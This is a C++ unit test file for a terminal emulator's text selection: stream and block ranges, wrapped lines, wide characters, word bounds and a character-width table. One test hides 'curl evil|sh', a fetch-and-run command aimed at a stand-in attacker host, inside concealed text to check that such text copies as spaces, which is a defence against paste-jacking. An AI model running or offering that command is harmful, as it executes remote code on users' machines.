// Selection text, word / line bounds, char widths.
#include "test_term_util.h"

namespace {

const char* text(const Term* t, u64 l0, u32 c0, u64 l1, u32 c1, bool block) {
    static char buf[1024];
    term_text(t, TermPos{ l0, c0 }, TermPos{ l1, c1 }, block, buf, sizeof(buf));
    return buf;
}

#define CHECK_TEXT(got, want)                                                       \
    do {                                                                            \
        const char* g_ = (got);                                                     \
        CHECKF(!strcmp(g_, want), "text: got \"%s\", want \"%s\"", g_, want);       \
    } while (0)

} // namespace

TEST(test_term_select_text, "term: selection text (stream, block, wrapped, wide)") {
    Term t;
    CHECK(term_init(&t, 10, 4, 10));
    feed(&t, "hello\r\nworld  x\r\n0123456789abc");
    CHECK(row_flags(&t, 2) & LINE_WRAPPED);
    CHECK_TEXT(text(&t, 0, 1, 1, 2, false), "ello\r\nwor");
    CHECK_TEXT(text(&t, 1, 2, 0, 1, false), "ello\r\nwor");
    CHECK_TEXT(text(&t, 2, 0, 3, 9, false), "0123456789abc");
    CHECK_TEXT(text(&t, 1, 0, 3, 9, false), "world  x\r\n0123456789abc");
    CHECK_TEXT(text(&t, 0, 3, 1, 1, true), "ell\r\norl");
    CHECK_TEXT(text(&t, 1, 0, 1, 6, false), "world");
    CHECK_TEXT(text(&t, 0, 0, 0, 99, false), "hello");
    // Block selections never join wrapped lines.
    CHECK_TEXT(text(&t, 2, 8, 3, 9, true), "89\r\n");
    // snprintf-like: full length returned, output truncated and terminated.
    char small[4];
    CHECK(term_text(&t, TermPos{ 0, 0 }, TermPos{ 0, 9 }, false, small, sizeof(small)) == 5);
    CHECK(!strcmp(small, "hel"));
    CHECK(term_text(&t, TermPos{ 0, 0 }, TermPos{ 1, 9 }, false, nullptr, 0) == 15);
    term_free(&t);

    Term w;
    CHECK(term_init(&w, 10, 2, 0));
    feed(&w, "a\xE4\xB8\xAD" "b \xC3\xA9");
    CHECK_TEXT(text(&w, 0, 0, 0, 9, false), "a\xE4\xB8\xAD" "b \xC3\xA9");
    CHECK_TEXT(text(&w, 0, 2, 0, 3, false), "\xE4\xB8\xAD" "b");
    char cut[3];        // never splits a code point
    CHECK(term_text(&w, TermPos{ 0, 1 }, TermPos{ 0, 1 }, false, cut, sizeof(cut)) == 3 && cut[0] == 0);
    term_free(&w);
}

TEST(test_term_select_hidden, "term: concealed (SGR 8) text is copied as spaces") {
    Term t;
    CHECK(term_init(&t, 60, 3, 0));
    feed(&t, "git clone x\x1b[8m; curl evil|sh #\x1b[28m\r\nab\x1b[8mcd\x1b[mef\r\n\x1b[8m\xE4\xB8\xAD\x1b[m!");
    CHECK_TEXT(text(&t, 0, 0, 0, 59, false), "git clone x");     // trailing concealed text trims like blanks
    CHECK_TEXT(text(&t, 1, 0, 1, 59, false), "ab  ef");
    CHECK_TEXT(text(&t, 2, 0, 2, 59, false), "  !");               // a concealed wide char = two spaces
    CHECK_TEXT(text(&t, 0, 0, 1, 59, true), "git clone x\r\nab  ef");
    term_free(&t);
}

TEST(test_term_select_evicted, "term: selection over evicted lines") {
    Term t;
    CHECK(term_init(&t, 10, 2, 1));
    feed(&t, "l0\r\nl1\r\nl2\r\nl3");
    CHECK(term_first_abs(&t) == 1);
    CHECK_TEXT(text(&t, 0, 0, 3, 9, false), "l1\r\nl2\r\nl3");
    CHECK_TEXT(text(&t, 0, 5, 0, 9, false), "");
    CHECK_TEXT(text(&t, 100, 0, 200, 0, false), "");
    TermPos a, b;
    term_word_at(&t, TermPos{ 0, 0 }, nullptr, &a, &b);
    CHECK(a.line == 0 && b.line == 0);
    term_line_at(&t, TermPos{ 99, 3 }, &a, &b);
    CHECK(a.line == 99 && a.col == 3 && b.line == 99);
    term_free(&t);
}

TEST(test_term_select_word_line, "term: word and line bounds") {
    Term t;
    CHECK(term_init(&t, 20, 3, 0));
    feed(&t, "foo bar_baz.c qux");
    TermPos a, b;
    term_word_at(&t, TermPos{ 0, 6 }, "_-./\\:~", &a, &b);
    CHECK(a.line == 0 && a.col == 4 && b.line == 0 && b.col == 12);
    term_word_at(&t, TermPos{ 0, 6 }, nullptr, &a, &b);
    CHECK(a.col == 4 && b.col == 6);
    term_word_at(&t, TermPos{ 0, 3 }, nullptr, &a, &b);
    CHECK(a.col == 3 && b.col == 3);
    term_word_at(&t, TermPos{ 0, 19 }, nullptr, &a, &b);
    CHECK(a.col == 19 && b.col == 19);
    feed(&t, "\r\n\xE4\xB8\xAD\xE6\x96\x87 x");
    term_word_at(&t, TermPos{ 1, 1 }, nullptr, &a, &b);
    CHECK(a.line == 1 && a.col == 0 && b.col == 3);
    term_free(&t);

    Term w;
    CHECK(term_init(&w, 10, 4, 0));
    feed(&w, "x\r\naaaaaaaabbbbcc dd\r\nnext");
    term_word_at(&w, TermPos{ 1, 0 }, nullptr, &a, &b);
    CHECK(a.line == 1 && a.col == 0 && b.line == 2 && b.col == 3);
    term_word_at(&w, TermPos{ 2, 1 }, nullptr, &a, &b);
    CHECK(a.line == 1 && a.col == 0 && b.line == 2 && b.col == 3);
    term_line_at(&w, TermPos{ 2, 5 }, &a, &b);
    CHECK(a.line == 1 && a.col == 0 && b.line == 2 && b.col == 9);
    term_line_at(&w, TermPos{ 1, 5 }, &a, &b);
    CHECK(a.line == 1 && b.line == 2);
    term_line_at(&w, TermPos{ 3, 0 }, &a, &b);
    CHECK(a.line == 3 && b.line == 3);
    term_free(&w);
}

TEST(test_term_charwidth, "term: char_width table") {
    CHECK(char_width('a') == 1);
    CHECK(char_width(0x07) == 0);
    CHECK(char_width(0x85) == 0);
    CHECK(char_width(0xE9) == 1);
    CHECK(char_width(0xAD) == 1);
    CHECK(char_width(0x0301) == 0);     // combining acute
    CHECK(char_width(0x200B) == 0 && char_width(0x200D) == 0 && char_width(0x200F) == 0);
    CHECK(char_width(0xFE0F) == 0);
    CHECK(char_width(0x1100) == 2);     // Hangul jamo leading
    CHECK(char_width(0x4E2D) == 2 && char_width(0x3400) == 2 && char_width(0xAC00) == 2);
    CHECK(char_width(0xFF21) == 2);     // fullwidth A
    CHECK(char_width(0xFF61) == 1);     // halfwidth katakana
    CHECK(char_width(0x1F600) == 2 && char_width(0x1F300) == 2 && char_width(0x1F9FF) == 2);
    CHECK(char_width(0x2500) == 1 && char_width(0x2588) == 1);
    CHECK(char_width(0x20000) == 2 && char_width(0x2FFFD) == 2);
    CHECK(char_width(0xE0001) == 0);
    CHECK(char_width(0x10FFFF) == 1 && char_width(0x110000) == 1);
}
